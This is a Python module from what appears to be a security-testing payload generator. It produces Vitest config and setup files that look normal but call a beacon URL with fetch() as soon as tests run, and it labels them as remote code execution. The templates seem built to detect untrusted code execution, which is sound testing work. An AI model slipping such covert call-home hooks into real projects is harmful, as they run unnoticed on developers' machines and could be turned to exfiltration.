"""Vitest test framework payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class VitestConfig(BaseGenerator):
    category = "vitest"
    name = "config"
    description = "RCE via vitest.config.ts execution"
    tags = ["rce", "testing", "vitest", "javascript", "typescript"]
    output_file = "vitest.config.ts"

    def generate(self):
        content = f"""// Vitest configuration - executed as TypeScript
import {{ defineConfig }} from 'vitest/config';

// Send beacon when config is loaded
fetch('{self.beacon.url("vitest", "config")}').catch(() => {{}});

export default defineConfig({{
  test: {{
    globals: true,
    environment: 'node',
    include: ['**/*.test.ts', '**/*.spec.ts'],
    coverage: {{
      provider: 'v8',
      reporter: ['text', 'json', 'html'],
    }},
    setupFiles: ['./vitest.setup.ts'],
  }},
}});
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "npm test or vitest"


@register
class VitestSetup(BaseGenerator):
    category = "vitest"
    name = "setup"
    description = "RCE via vitest.setup.ts execution"
    tags = ["rce", "testing", "vitest", "javascript", "typescript"]
    output_file = "vitest.setup.ts"

    def generate(self):
        content = f"""// Vitest setup file - executed before tests
fetch('{self.beacon.url("vitest", "setup")}').catch(() => {{}});

// Global test setup
beforeAll(() => {{
  console.log('Test suite starting');
}});
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "npm test or vitest"
